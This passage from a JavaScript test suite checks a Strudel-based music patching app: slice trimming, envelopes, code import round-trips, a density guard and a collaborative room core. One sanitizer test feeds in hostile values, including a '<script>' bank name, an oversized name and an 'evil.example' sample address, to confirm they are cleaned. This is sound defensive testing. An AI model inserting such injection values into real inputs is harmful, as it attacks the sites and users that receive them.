        toFile.type === 'samplesource' && toFile.src === '' && toFile.gain === 0.4 && toFile.speed === 2 && toFile.lpf === 900 && toFile.alt.name === 'bd*2 [hh sd]' && toFile.alt.bank === 'RolandTR909' && toFile.alt.fit === 'on'
        && back.type === 'sample' && back.name === 'bd*2 [hh sd]' && back.bank === 'RolandTR909' && back.fit === 'on' && back.gain === 0.4 && back.alt.src === 'github:o/r@main/kick.wav' && again.type === 'samplesource' && again.src === 'github:o/r@main/kick.wav');
      const gg = eg(), srcN = mn('sample', 0, 0, { name: 'bd' }), sl2 = mn('slice', 0, 0, { n: 4, order: '0 1 2 3', mode: 'slice' }), oo = mn('output', 0, 0, {}); gg.nodes.push(srcN, sl2, oo);
      gg.wires.push({ id: 'a', from: { node: srcN.id, port: 'out' }, to: { node: sl2.id, port: 'in' } }, { id: 'b', from: { node: sl2.id, port: 'out' }, to: { node: oo.id, port: 'in' } }); normalize(gg);
      flipSource(srcN, 'file', parseSampleSpec('github:o/r@main/kick.wav').canonical);
      const ccw = compile(gg), kept = gg.wires.length === 2 && ccw.run.includes(sampleNameSync('github:o/r@main/kick.wav')) && /\.slice\(4/.test(ccw.code);
      const stored = cleanGraph(JSON.parse(JSON.stringify(gg))), srcAfter = stored.nodes.find((n) => n.id === srcN.id);
      const evil = JSON.parse(JSON.stringify(gg)); evil.nodes.find((n) => n.id === srcN.id).alt = { name: 'x'.repeat(5000), bank: '<script>', fit: 'maybe', extra: 1 }; const eAlt = cleanGraph(evil).nodes.find((n) => n.id === srcN.id).alt;
      const evil2 = JSON.parse(JSON.stringify(gg)); evil2.nodes.find((n) => n.id === srcN.id).type = 'sample'; evil2.nodes.find((n) => n.id === srcN.id).params = { name: 'bd' }; evil2.nodes.find((n) => n.id === srcN.id).alt = { src: 'https://evil.example/a.wav' }; const eAlt2 = cleanGraph(evil2).nodes.find((n) => n.id === srcN.id).alt;
      check('after the switch the cables stay and the Slice still follows the file; the remembered side survives a save and a reload, and a hostile one (long text, a bank that does not exist, a non-GitHub address) is cleaned to safe values ' + JSON.stringify([eAlt.name.length, eAlt.bank, eAlt.fit, eAlt2]),
        kept && srcAfter.type === 'samplesource' && srcAfter.alt.name === 'bd' && eAlt.name.length <= 200 && !('extra' in eAlt) && eAlt2.src === ''); }
    // A trimmed Source or Bank Sample feeding a Slice: Strudel lets a begin/end already on the sound win over the Slice's own ({begin, end, ...sound}), so s("x").end(0.85).slice(7, ...) ended every part at 0.85. The Slice now writes the trim as the part boundaries.
    { const { importStrudel } = await import('../src/importer.js'), { guardCode } = await import('../src/guard.js');
      const parts = async (c) => (await evaluate(c, false)).queryArc(0, 1).filter((h) => h.hasOnset()).map((h) => [h.whole.begin.toFraction(), +h.value.begin.toFixed(4), +h.value.end.toFixed(4)]);
      const build = (type, params, slice) => { const g = eg(), a = mn(type, 0, 0, params), sl = mn('slice', 0, 0, slice), o = mn('output', 0, 0, {}); g.nodes.push(a, sl, o);
        g.wires.push({ id: 'a', from: { node: a.id, port: 'out' }, to: { node: sl.id, port: 'in' } }, { id: 'b', from: { node: sl.id, port: 'out' }, to: { node: o.id, port: 'in' } }); normalize(g); return g; };
      const SRC = 'github:o/r@main/k.wav', mk = (slice) => build('samplesource', { src: SRC, attack: 0, decay: 0.7, release: 1, lpf: 2521, gain: 1.04, pan: 1, end: 0.85 }, slice);
      const g1 = mk({ n: 7, order: '0 1 3 6', mode: 'slice' }), c1 = compile(g1), ev1 = await parts(c1.run.replace(/\bpbsrc_[0-9a-f]+/, 'x'));
      const okParts = ev1.length === 4 && ev1.every(([, b, e], i) => { const idx = [0, 1, 3, 6][i]; return Math.abs(b - (0.85 * idx) / 7) < 1e-3 && Math.abs(e - (0.85 * (idx + 1)) / 7) < 1e-3; });
      check('a Source trimmed to end at 0.85 feeding slice(7, "0 1 3 6") plays each part between its own boundaries inside 0..0.85 (the last part ends at 0.85, none past it) ' + JSON.stringify(ev1), okParts && /\.slice\(\[0, 0\.12143/.test(c1.code) && !/\.end\(0\.85\)/.test(c1.code) && guardCode(c1.run) === null && c1.issues.length === 0);
      const gb = build('sample', { name: 'bev', gain: 1.04, end: 0.85 }, { n: 7, order: '0 1 3 6', mode: 'slice' }), cb = compile(gb).code, back = importStrudel(cb), bn = back.graph.nodes, bsrc = bn.find((x) => x.type === 'sample'), bsl = bn.find((x) => x.type === 'slice');
      check('that code, written for a Bank Sample, reads back as the same Sample (end 0.85) and a plain 7-part Slice with nothing skipped, writing the same code again and the same part boundaries (a pbsrc_ name reads back as a plain sound name; a board being edited keeps its Source)', !!bsrc && !!bsl && bsrc.params.end === 0.85 && bsrc.params.begin === 0 && bsl.params.n === 7 && bsl.params.order === '0 1 3 6' && back.report.skipped.length === 0 && compile(back.graph).code === cb && JSON.stringify(await parts(cb)) === JSON.stringify(await parts(compile(back.graph).code)));
      const g2 = build('samplesource', { src: SRC, begin: 0.2, end: 0.6 }, { n: 4, order: '0 2 1 3', mode: 'slice' }), p2 = await parts(compile(g2).run.replace(/\bpbsrc_[0-9a-f]+/, 'x'));
      check('a Source trimmed 0.2 to 0.6 into slice(4, ...) cuts quarters of that range (0.2-0.3, 0.4-0.5, 0.3-0.4, 0.5-0.6) ' + JSON.stringify(p2), JSON.stringify(p2.map(([, b, e]) => [b, e])) === JSON.stringify([[0.2, 0.3], [0.4, 0.5], [0.3, 0.4], [0.5, 0.6]]));
      const g3 = build('sample', { name: 'bev', begin: 0.25, end: 0.75 }, { n: 2, order: '0 1', mode: 'slice' }), c3 = compile(g3);
      check('a trimmed Bank Sample into a Slice does the same (no .begin or .end before the slice)', /\.slice\(\[0\.25, 0\.5, 0\.75\]/.test(c3.code) && !/\.begin\(|\.end\(/.test(c3.code));
      const g4 = build('samplesource', { src: SRC, end: 0.85 }, { n: 4, order: '0 1', mode: 'splice' }), c4 = compile(g4);
      check('a trimmed Source into a splice (which cannot take boundaries) drops the trim and says so, instead of writing .end() before the splice', !/\.end\(/.test(c4.code) && /splice\(4,/.test(c4.code) && c4.issues.some((i) => /Splice/.test(i.msg)));
      const g5 = build('samplesource', { src: SRC }, { n: 4, order: '0 1', mode: 'slice' });
      check('an untrimmed Source into a Slice still writes the plain slice(4, ...)', /\.slice\(4, "0 1"\)/.test(compile(g5).code));
      const bad = ['$: s("x").slice([0, 0.3, 0.4], "0 1")', '$: s("x").slice([0, 0.5, 1, 0.7], "0 1")', '$: s("x").slice([0.5, 0.5, 0.5], "0 1")', '$: s("x").splice([0, 0.5, 1], "0 1")', '$: note("c3").slice([0, 0.5, 1], "0 1")'].map((c) => importStrudel(c).graph.nodes.some((x) => x.type === 'slice'));
      check('a boundary list that goes backwards, is flat, is used with splice, or sits on notes stays as written code; one that rises but is not equal parts is now read as dragged cuts [' + bad.join() + ']', bad[0] === true && bad.slice(1).every((x) => !x)); }
    // The code a person copies or opens in strudel.cc must play in Strudel: a Source is written the way Strudel names a GitHub file, samples({ name: ['file.wav'] }, 'github:owner/repo/ref') and s("name"); the app runs its own hashed-name version
    { const { importStrudel } = await import('../src/importer.js'), { sampleNameSync } = await import('../src/samplesource.js');
      const board = (srcs, extra = []) => { const g = eg(), o = mn('output', 0, 0, {}); g.nodes.push(o); srcs.forEach((p, i) => { const n = mn(p.type || 'samplesource', 0, i * 80, p.params); g.nodes.push(n); g.wires.push({ id: 'w' + i, from: { node: n.id, port: 'out' }, to: { node: o.id, port: 'in' } }); }); normalize(g); return g; };
      const SP = 'github:switchangel/breaks@main/10_break.wav', owner = board([{ params: { src: SP, attack: 0, decay: 0.7, release: 1, lpf: 2521, gain: 1.04, pan: 1, end: 0.85 } }]);
      // the owner's case, made into a board with a Slice: portable text vs what runs
      const sl = mn('slice', 0, 0, { n: 7, order: '0 1 3 6', mode: 'slice' }), g1 = eg(), s1 = mn('samplesource', 0, 0, { src: SP, attack: 0, decay: 0.7, release: 1, lpf: 2521, gain: 1.04, pan: 1, end: 0.85 }), o1 = mn('output', 0, 0, {}); g1.nodes.push(s1, sl, o1);
      g1.wires.push({ id: 'a', from: { node: s1.id, port: 'out' }, to: { node: sl.id, port: 'in' } }, { id: 'b', from: { node: sl.id, port: 'out' }, to: { node: o1.id, port: 'in' } }); normalize(g1);
      const c1 = compile(g1), hash = sampleNameSync(SP);
      const table = {}; globalThis.samples = (map, base) => { for (const [k, v] of Object.entries(map)) table[k] = base + '/' + v[0]; };   // stands in for Strudel's loader: records what each name points to
      const evx = async (c) => (await evaluate(c, false)).queryArc(0, 1).filter((h) => h.hasOnset()).map((h) => JSON.stringify(Object.entries(h.value).filter(([k]) => k !== 'color' && k !== 's').sort()) + '@' + h.whole.begin.toFraction()).sort().join('|');
      const portableEvents = await evx(c1.code), runEvents = await evx(c1.run), sNames = async (c) => [...new Set((await evaluate(c, false)).queryArc(0, 1).filter((h) => h.hasOnset()).map((h) => h.value.s))].join();
      const pn = await sNames(c1.code), rn = await sNames(c1.run); delete globalThis.samples;
      check('the owner\'s board in Strudel as written (samples line and readable name) plays the same events as what the app runs, and the name points at the right file ' + JSON.stringify({ pn, rn, table, head: c1.code.split('\n')[0] }),
        portableEvents === runEvents && portableEvents.length > 0 && pn === '10_break'.replace(/^/, 'src_') && rn === hash && table.src_10_break === 'github:switchangel/breaks/main/10_break.wav' && /^samples\(\{ src_10_break: \['10_break\.wav'\] \}, 'github:switchangel\/breaks\/main'\)\n\n/.test(c1.code) && !/samples\(|github/.test(c1.run) && !/pbsrc_/.test(c1.code) && c1.run.startsWith('setcpm'));
      const back = importStrudel(c1.code), bs = back.graph.nodes.find((x) => x.type === 'samplesource'), bsl = back.graph.nodes.find((x) => x.type === 'slice');
      check('and that text reads back into the same Source (same address, trim and envelope) and Slice, writing exactly the same text again', !!bs && bs.params.src === SP && bs.params.end === 0.85 && bs.params.decay === 0.7 && !!bsl && bsl.params.n === 7 && compile(back.graph).code === c1.code);
      const two = compile(board([{ params: { src: 'github:a/x@main/kick.wav' } }, { params: { src: 'github:b/y@main/Kick.wav' } }, { params: { src: 'github:a/x@main/sub/snare.wav' } }, { type: 'sample', params: { name: 'bd snare_2' } }])), head2 = two.code.split('\n\n')[0];
      check('two files named kick from different repositories get kick and kick_2, files from one repository share one samples() line, and a name a Bank sample already uses is skipped ' + JSON.stringify(head2), /kick: \['kick\.wav'\]/.test(head2) && /kick_2: \['Kick\.wav'\]/.test(head2) && /snare: \['sub\/snare\.wav'\]/.test(head2) && head2.split('\n').length === 2 && !/snare_2: /.test(head2) && two.run.split('pbsrc_').length === 4);
      const same = compile(board([{ params: { src: SP } }, { params: { src: SP, gain: 0.5 } }]));
      check('the same file in two Sources is named once', (same.code.match(/src_10_break: /g) || []).length === 1 && (same.code.match(/s\("src_10_break"\)/g) || []).length === 2);
      const odd = compile(board([{ params: { src: 'github:o/r@main/K.i.c.k-2.wav' } }, { params: { src: 'github:o/r@main/' + 'a'.repeat(50) + '.wav' } }]));
      check('odd file names become safe names (dots and dashes to underscores, long names cut, a leading digit prefixed)', /k_i_c_k_2: \['K\.i\.c\.k-2\.wav'\]/.test(odd.code) && new RegExp("a{24}: \\['a{50}\\.wav'\\]").test(odd.code));
      void owner; }
    // The envelope switch of a Source / Bank Sample: Off writes no attack, decay or release; On writes the stages above 0 (so decay(0.05) and release(0.01) can be written, which differ from "not set" in Strudel); old boards keep their sound
    { const { importStrudel } = await import('../src/importer.js'), { cleanGraph } = await import('../src/validate.js');
      const one = (type, params) => { const g = eg(), n = mn(type, 0, 0, params), o = mn('output', 0, 0, {}); g.nodes.push(n, o); g.wires.push({ id: 'w', from: { node: n.id, port: 'out' }, to: { node: o.id, port: 'in' } }); normalize(g); return g; };
      const SRC = 'github:o/r@main/k.wav', env = (type, extra) => compile(one(type, type === 'sample' ? { name: 'bev', ...extra } : { src: SRC, ...extra })).run.replace(/pbsrc_[0-9a-f]+/, 'N');
      const offC = env('samplesource', { attack: 0.2, decay: 0.5, release: 1, env: 'off' }), onC = env('samplesource', { attack: 0.2, decay: 0.5, release: 1, env: 'on' }), partC = env('samplesource', { attack: 0.2, env: 'on' }), restC = env('sample', { release: 0.01, decay: 0.05, env: 'on' });
      const inst = (extra) => { const g = eg(), m = mn('melody', 0, 0, {}), n = mn('synth', 0, 0, { attack: 0.3, decay: 0.2, sustain: 0.4, release: 0.5, ...extra }), o = mn('output', 0, 0, {}); g.nodes.push(m, n, o); g.wires.push({ id: 'w1', from: { node: m.id, port: 'out' }, to: { node: n.id, port: 'in' } }, { id: 'w2', from: { node: n.id, port: 'out' }, to: { node: o.id, port: 'in' } }); normalize(g); return compile(g).run; };
      const iOn = inst({}), iOff = inst({ env: 'off' });
      const withFx = (fxMuted, srcMuted) => { const g = eg(), m = mn('melody', 0, 0, {}), n = mn('synth', 0, 0, {}), f = mn('filter', 0, 0, { lpf: 800 }), o = mn('output', 0, 0, {}); m.muted = !!srcMuted; f.muted = !!fxMuted; g.nodes.push(m, n, f, o); g.wires.push({ id: 'w1', from: { node: m.id, port: 'out' }, to: { node: n.id, port: 'in' } }, { id: 'w2', from: { node: n.id, port: 'out' }, to: { node: f.id, port: 'in' } }, { id: 'w3', from: { node: f.id, port: 'out' }, to: { node: o.id, port: 'in' } }); normalize(g); return compile(g); };
      { const fOn = withFx(false), fOff = withFx(true), sOff = withFx(false, true);
        check('Switched-off effect: it stays in the code as a comment line, the rest runs, and the sound is the same as with it removed ' + JSON.stringify(fOff.code), /\n\s*\/\/ \.lpf\(800\)/.test(fOff.code) && /lpf\(800\)/.test(fOn.code) && !/(^|\n)\s*\.lpf\(800\)/.test(fOff.code) && !!fOff.code.match(/\n\s*\.s\(|\.s\(/));
        check('Switched-off Source/Melody: the whole $: block stays as comments, nothing plays, and the evaluated code has no live $: ' + JSON.stringify(sOff.code), /\/\/ \$: /.test(sOff.code) && !/(^|\n)\$: /.test(sOff.code)); }
      check('Instrument: the envelope switch is on by default and writes the four stages; off writes none of them and keeps the other calls ' + JSON.stringify([iOn.match(/\.(attack|decay|sustain|release)\(/g), iOff.match(/\.(attack|decay|sustain|release)\(/g)]), (iOn.match(/\.(attack|decay|sustain|release)\(/g) || []).length === 4 && !/\.(attack|decay|sustain|release)\(/.test(iOff) && /\.s\(/.test(iOff) && mn('synth', 0, 0, {}).params.env === 'on');
      check('Source: with the envelope Off none of attack, decay and release is written even if they have values; On writes the stages above 0 only; decay 0.05 and release 0.01 can now be written ' + JSON.stringify([/attack|decay|release/.test(offC), onC.match(/\.(attack|decay|release)\([^)]*\)/g), partC.match(/\.(attack|decay|release)\([^)]*\)/g), restC.match(/\.(attack|decay|release)\([^)]*\)/g)]),
        !/attack|decay|release/.test(offC) && onC.includes('.attack(0.2)') && onC.includes('.decay(0.5)') && onC.includes('.release(1)') && partC.includes('.attack(0.2)') && !/decay|release/.test(partC) && restC.includes('.decay(0.05)') && restC.includes('.release(0.01)'));
      check('Bank Sample: a new one has the envelope off and writes none; one made with a release value has it on (a lesson, an import or a test that names a stage means it)', mn('sample', 0, 0, { name: 'bd' }).params.env === 'off' && mn('sample', 0, 0, { name: 'bd', release: 1 }).params.env === 'on' && mn('samplesource', 0, 0, { src: SRC, decay: 0.3 }).params.env === 'on' && mn('sample', 0, 0, { name: 'bd', release: 1, env: 'off' }).params.env === 'off' && !/attack|decay|release/.test(env('sample', {})));
      const old = (params) => cleanGraph({ v: 1, nodes: [{ id: 'a', type: 'sample', x: 0, y: 0, params: { name: 'bev', ...params } }, { id: 'o', type: 'output', x: 0, y: 0, params: {} }], wires: [{ id: 'w', from: { node: 'a', port: 'out' }, to: { node: 'o', port: 'in' } }] });
      const oldRows = [{}, { attack: 0.001, decay: 0.05, release: 0.01 }, { attack: 0.5, decay: 0.05, release: 0.01 }, { attack: 0.001, decay: 0.3, release: 0.01 }, { attack: 0.001, decay: 0.05, release: 1.5 }, { attack: 0, decay: 0.05, release: 0.01 }].map((x) => { const g = (old(x).graph || old(x)), n = g.nodes[0], code = compile(g).run; return { env: n.params.env, a: n.params.attack, d: n.params.decay, r: n.params.release, code: (code.match(/\.(attack|decay|release)\([^)]*\)/g) || []).join('') }; });
      check('a board saved before the switch keeps its sound: knobs that rested at 0.001, 0.05 and 0.01 become none and the envelope is off; knobs that were moved stay and it is on; the written envelope calls are the same as before ' + JSON.stringify(oldRows),
        oldRows[0].env === 'off' && oldRows[1].env === 'off' && oldRows[1].code === '' && oldRows[2].env === 'on' && oldRows[2].a === 0.5 && oldRows[2].d === 0 && oldRows[2].code === '.attack(0.5)' && oldRows[3].env === 'on' && oldRows[3].code === '.decay(0.3)' && oldRows[4].env === 'on' && oldRows[4].code === '.release(1.5)' && oldRows[5].env === 'off' && oldRows[5].code === '');
      const forged = (v) => { const g = old({ env: v, attack: 0.3 }); return (g.graph || g).nodes[0].params.env; };
      check('a hostile envelope setting is cleaned to off or on', forged('maybe') === 'off' && forged('on') === 'on' && forged({}) === 'off');
      // real code: the calls come back as the same envelope and the same events
      const lines = ['$: s("bev").release(0.01)', '$: s("bev").decay(0.05)', '$: s("bev").attack(0.001).release(0.5)', '$: s("bev").attack(0.2).decay(0.4).release(1).gain(0.8)', '$: s("bev*2").release(2)', '$: s("bev").gain(0.8)'], rows = [];
      for (const src of lines) { const r = importStrudel(src), code = compile(r.graph).code, a = await evs(src, 4), b = await evs(code, 4), n = r.graph.nodes.find((x) => x.type === 'sample');
        rows.push({ src: src.slice(4), env: n.params.env, skipped: r.report.skipped.length, same: JSON.stringify(a) === JSON.stringify(b), back: /\.(attack|decay|release)\(/.test(src) === /\.(attack|decay|release)\(/.test(code) }); }
      check('envelope calls from code (release(0.01) and decay(0.05) included) import with the envelope on, write the same calls and play the same events; code with none leaves it off ' + JSON.stringify(rows.map((r) => [r.env, r.same, r.back])), rows.every((r) => r.skipped === 0 && r.same && r.back) && rows.slice(0, 5).every((r) => r.env === 'on') && rows[5].env === 'off');
      const a0 = importStrudel('$: s("bev").attack(0).release(0.5)'), a0n = a0.graph.nodes.find((x) => x.type === 'sample');
      check('attack(0) is read as attack 0.001 (the shortest attack Strudel uses, the same sound; 0 means none in the module) with the envelope on, and release kept', a0n.params.env === 'on' && a0n.params.attack === 0.001 && a0n.params.release === 0.5 && a0.report.skipped.length === 0);
      const rb = importStrudel('$: s("bev").release(0.01)'), rbc = compile(rb.graph).code;
      check('release(0.01) is written back as release(0.01), not dropped', /\.release\(0\.01\)/.test(rbc)); }
    // 0015 F4: a Chord Sequencer chooses its voicing list per branch, by the module that reads it, not by any cable that leaves it
    { const N = (g, ty, p = {}) => { const n = mn(ty, 0, 0, p); g.nodes.push(n); return n; }, W = (g, a, b) => g.wires.push({ id: 'w' + g.wires.length, from: { node: a.id, port: 'out' }, to: { node: b.id, port: 'in' } });
      const mkChord = (g) => { const ch = N(g, 'chords', { mode: 'turns', steps: 1 }); ch.params.cells = [{ sym: 'C', d: null, len: 1 }]; return ch; };
      const evl = async (code) => String(await evs(code));
      { const g = eg(), ch = mkChord(g), sy = N(g, 'synth', { wave: 'sine' }), o = N(g, 'output'), a = N(g, 'arp', cleanParams('arp', { style: '0 1 2', size: 3, tones: 'own' })); W(g, ch, sy); W(g, sy, o); W(g, ch, a); normalize(g); const alone = compile((() => { const h = eg(), c2 = mkChord(h), s2 = N(h, 'synth', { wave: 'sine' }), o2 = N(h, 'output'); W(h, c2, s2); W(h, s2, o2); normalize(h); return h; })()).run, withArp = compile(g).run;
        check('Arpeggiate (0015 F4): an unconnected Arpeggiate "chord only" on the same Chord Sequencer does not change the audible branch (same code, no dict("legacy"))', alone === withArp && !/legacy/.test(withArp) && await evl(withArp) === await evl(alone)); }
      { const g = eg(), ch = mkChord(g), a = N(g, 'arp', cleanParams('arp', { style: '0 1 2', size: 3, tones: 'own' })), s1 = N(g, 'synth', { wave: 'sine' }), s2 = N(g, 'synth', { wave: 'sawtooth' }), o = N(g, 'output'); W(g, ch, a); W(g, a, s1); W(g, ch, s2); W(g, s1, o); W(g, s2, o); normalize(g); const code = compile(g).run;
        const lines = code.split('\n'), arpAt = lines.findIndex((l) => /\.arp\(/.test(l)), plainAt = lines.findIndex((l) => /sawtooth/.test(l));
        check('Arpeggiate (0015 F4): with a "chord only" Arpeggiate and a plain Synth on one Chord Sequencer, the arpeggio branch uses the chord\'s own notes and the other keeps the default voicing', /legacy/.test(code) && (code.match(/legacy/g) || []).length === 1 && arpAt >= 0 && plainAt >= 0); } }
    // 0014 F1, F2, F4: a chord voice with a slowdown and repeated modifiers are no longer simplified on import (events replayed in real Strudel), and a plain big grid is counted by the guard
    { const { importStrudel } = await import('../src/importer.js'), { guardCode } = await import('../src/guard.js'); const rows = [];
      for (const pat of ['[c3/2,e3]', '[c3,e3/2]', '[[c3/2,e3]@2 d3]', '[c3@2@3 d3]', '[c3 d3]!2!3', '[c3 d3]*2*3', '[c3 d3]!2', '[c3@3 d3]']) {
        const src = `$: note("${pat}").s("sine")`, r = importStrudel(src), code = compile(r.graph).code;
        rows.push({ pat, same: JSON.stringify(await evs(src, 4)) === JSON.stringify(await evs(code, 4)), kept: code.includes(pat) }); }
      check('Import (0014 F1, F2): a slowdown inside a chord, repeated @ or ! on one step, and the plain forms next to them play the same events as the code they came from [' + rows.filter((x) => !x.same).map((x) => x.pat).join(' ') + ']', rows.every((x) => x.same));
      check('Import (0014 F1, F2): what the reader cannot carry exactly keeps its text instead of a simpler grid', rows.filter((x) => ['[c3/2,e3]', '[c3,e3/2]', '[c3@2@3 d3]', '[c3 d3]!2!3'].includes(x.pat)).every((x) => x.kept));
      const grid = Array(16).fill('[' + Array(12).fill('c3').join(' ') + ']').join(' ');
      check('Guard (0014 F4): a plain 16 x 12 grid is allowed alone and with .fast(5) (960 events) but refused with .fast(6) (1,152), the same as its `*1` spelling', guardCode(`$: note("${grid}").s("sine")`) === null && guardCode(`$: note("${grid}").fast(5).s("sine")`) === null && /too dense/.test(guardCode(`$: note("${grid}").fast(6).s("sine")`) || '') && /too dense/.test(guardCode(`$: note("[${grid}]*1").fast(6).s("sine")`) || '')); }
    // 0017 F1, F3 to F7: the rooms core refuses boards past the size cap, keeps cable order, undoes in a sensible order without taking others' cables, is all or nothing, keeps a client's view valid, counts bytes
    { const R = await import('../src/roomops.js'), G = await import('../src/graph.js'), MM = await import('../src/modules.js');
      const base = () => R.settle(G.emptyGraph());
      { const core = R.createRoomCore(base()); let ok = 0, firstRefusal = '';
        for (let i = 0; i < 400; i++) { const n = G.makeNode('codesource', 0, 0, { code: 's("bd") //' + 'x'.repeat(3900) }); n.id = 'n' + i; const r = core.receive([{ op: 'addNode', node: n }]); if (r.ok) ok++; else if (!firstRefusal) firstRefusal = r.reason; }
        check('Rooms core (0017 F1): 400 small additions of 4,000-character code modules stop at the shared-board size cap, and the stored board stays under it [' + ok + ' accepted]', ok > 100 && ok < 400 && /larger than a board may be/.test(firstRefusal) && R.bytesOf({ nodes: core.graph.nodes, wires: core.graph.wires, groups: core.graph.groups || [] }) <= 1500000); }
      check('Rooms core (0017 F7): message size is counted in UTF-8 bytes, so 70,000 emoji (280 KB on the wire) is refused', R.checkOps([{ op: 'setParam', id: 'm', key: 'cells', value: '\u{1F600}'.repeat(70000) }]) !== null && R.checkOps([{ op: 'setParam', id: 'm', key: 'cells', value: 'abc' }]) === null);
      // 0021 F4: a dense board that is accepted (400 modules, 1500 cables, long chains) must not make every change cost seconds: the validation reads an index, not every cable per question
      { const g = G.emptyGraph(), ids = []; const src = G.makeNode('code', 0, 0, {}); src.id = 'src'; g.nodes.push(src); ids.push('src');
        for (let i = 0; i < 398; i++) { const n = G.makeNode('fast', i * 10, 50); n.id = 'f' + i; g.nodes.push(n); ids.push(n.id); }
        const out = G.makeNode('output', 9999, 0); out.id = 'out'; g.nodes.push(out);
        let w = 0; for (let i = 1; i < ids.length && w < 1498; i++) for (let k = 1; k <= 4 && i - k >= 0 && w < 1498; k++) g.wires.push({ id: 'w' + w++, from: { node: ids[i - k], port: 'out' }, to: { node: ids[i], port: 'in' } });
        let core = null, why = ''; try { core = R.createRoomCore(g); } catch (e) { why = e.message; }
        if (core) { const ms = []; for (let i = 0; i < 4; i++) { const b = JSON.parse(JSON.stringify(core.graph)); b.nodes[5].x = 1000 + i; const t = performance.now(); const r = core.receive(R.diffGraph(core.graph, b)); ms.push(performance.now() - t); if (!r.ok) why = r.reason; }
          check('Live room (0021 F4): a change on a dense accepted board (400 modules, 1500 cables) is applied well under a second (it took about 2 s before)', !why && Math.max(...ms) < 800, why || ms.map((x) => x.toFixed(0)).join(' ') + ' ms');
        } else check('Live room (0021 F4): the dense board is accepted or refused cleanly', !!why); }
      // 0022 F5: a drag (only x or y changes) skips the whole-board check, and a dense four-input Stack board is no worse than the Fast chain on a full-check change
      { const g = G.emptyGraph(), ids = []; const src = G.makeNode('code', 0, 0, {}); src.id = 'src'; g.nodes.push(src); ids.push('src');
        for (let i = 0; i < 398; i++) { const n = G.makeNode('stack', i * 10, 50, { n: 4 }); n.id = 's' + i; g.nodes.push(n); ids.push(n.id); }
        const out = G.makeNode('output', 9999, 0); out.id = 'out'; g.nodes.push(out);
        let w = 0; for (let i = 1; i < ids.length && w < 1498; i++) for (let k = 1; k <= 4 && i - k >= 0 && w < 1498; k++) g.wires.push({ id: 'w' + w++, from: { node: ids[i - k], port: 'out' }, to: { node: ids[i], port: 'in' + k } });
        let core = null, why = ''; try { core = R.createRoomCore(g); } catch (e) { why = e.message; }
        if (core) { const kept = core.graph.wires.length, mv = []; const one = (f, into) => { const b = JSON.parse(JSON.stringify(core.graph)); f(b); const t = performance.now(); const r = core.receive(R.diffGraph(core.graph, b)); into.push(performance.now() - t); if (!r.ok) why = r.reason; };
          for (let i = 0; i < 4; i++) one((b) => { b.nodes[5].x = 2000 + i; b.nodes[6].y = 300 + i; }, mv);
          check('Live room (0022 F5): moving modules on a dense four-input Stack board is applied in a few milliseconds and the cables are untouched', !why && kept > 1400 && Math.max(...mv) < 50 && core.graph.wires.length === kept, why || kept + ' cables, ' + mv.map((x) => x.toFixed(1)).join(' ') + ' ms'); }
        else check('Live room (0022 F5): the dense Stack board is accepted or refused cleanly', !!why); }
      { const core = R.createRoomCore(base()); const a = G.makeNode('synth', 5, 6, {}); a.id = 'a'; core.receive([{ op: 'addNode', node: a }]); const before = JSON.stringify(core.graph), rev = core.rev;
        const r = core.receive([{ op: 'addNode', node: { ...a } }, { op: 'setField', id: 'a', key: 'x', value: 123 }]);
        check('Rooms core (0017 F5): a message with a duplicate add and an edit is refused as a whole, nothing is applied and the revision stays', r.ok === false && /as a whole/.test(r.reason) && JSON.stringify(core.graph) === before && core.rev === rev);
        const gone = core.receive([{ op: 'removeNode', id: 'zz' }, { op: 'setField', id: 'a', key: 'x', value: 40 }]);
        check('Rooms core (0017 F5): a remove of something already gone is a harmless race: the rest applies and the answer says what was dropped', gone.ok === true && gone.dropped.includes('already gone') && core.graph.nodes.find((n) => n.id === 'a').x === 40); }
      // order
      const board = () => { const g = G.emptyGraph(), N = (t, id) => { const n = G.makeNode(t, 0, 0, {}); n.id = id; g.nodes.push(n); return n; }; const a = N('codesource', 'a'), b = N('codesource', 'b'), f = N('fast', 'f'), o = N('output', 'o');
        const W = (id, x, y) => g.wires.push({ id, from: { node: x.id, port: 'out' }, to: { node: y.id, port: 'in' } }); W('w1', a, f); W('w2', b, f); W('w3', f, o); return R.settle(g); };
      { const g = board(), rev = { ...g, nodes: [...g.nodes].reverse(), wires: [...g.wires].reverse() }, ops = R.diffGraph(g, rev), back = R.applyOps(g, ops).graph;
        check('Rooms core (0017 F3): a board with its modules and cables in another order is a change (setOrder), and applying it gives that order', ops.some((o) => o.op === 'setOrder') && JSON.stringify(back.wires.map((w) => w.id)) === '["w3","w2","w1"]' && JSON.stringify(back.nodes.map((n) => n.id)) === JSON.stringify(rev.nodes.map((n) => n.id)));
        const before = board(), after = { ...before, wires: before.wires.filter((w) => w.id !== 'w1') }, fwd = R.diffGraph(before, after), inv = R.guardedInverse(fwd, before, after), undone = R.applyOps(after, inv.ops).graph;
        check('Rooms core (0017 F3): removing the first of two cables into one input and undoing puts it back FIRST (the order of the stack, and of a cut group)', JSON.stringify(undone.wires.map((w) => w.id)) === '["w1","w2","w3"]' && inv.skipped.length === 0); }
      // undo
      { const g = board(), fwd = [{ op: 'removeNode', id: 'f' }], after = R.applyOps(g, fwd).graph, inv = R.invertOps(fwd, g), undone = R.applyOps(after, inv).graph;
        check('Rooms core (0017 F4): undoing a direct removal of a module brings the module back before its cables, so all of its cables return', after.wires.length === 0 && [...undone.wires.map((w) => w.id)].sort().join() === 'w1,w2,w3' && undone.nodes.some((n) => n.id === 'f'));
        const before = board(), s = G.makeNode('synth', 0, 0, {}); s.id = 's'; const mine = [{ op: 'addNode', node: s }], withS = R.applyOps(before, mine).graph;
        const cur = { ...withS, wires: [...withS.wires, { id: 'wx', from: { node: 's', port: 'out' }, to: { node: 'o', port: 'in' } }] }, u = R.guardedInverse(mine, before, cur);
        check('Rooms core (0017 F4): undoing my add of a module does not delete a cable somebody else connected to it since, and says so', !u.ops.some((o) => o.op === 'removeNode') && u.skipped.some((x) => /connected a cable/.test(x)));
        const u2 = R.guardedInverse(mine, before, withS);
        check('Rooms core (0017 F4): with nobody else involved the same undo removes the module', u2.ops.some((o) => o.op === 'removeNode' && o.id === 's') && u2.skipped.length === 0); }
      // client view and revisions
      { const g = board(), m = G.makeNode('melody', 0, 0, {}); m.id = 'm'; m.params.steps = 4; g.nodes.push(m); const base0 = R.settle(g), sync = R.createSync(base0, 0);
        sync.local('p1', [{ op: 'setParam', id: 'm', key: 'cells', value: base0.nodes.find((n) => n.id === 'm').params.cells.map((c, i) => (i === 3 ? { ...c, n: 'c3' } : c)) }]);
        sync.remote([{ op: 'setParam', id: 'm', key: 'steps', value: 2 }], 1);
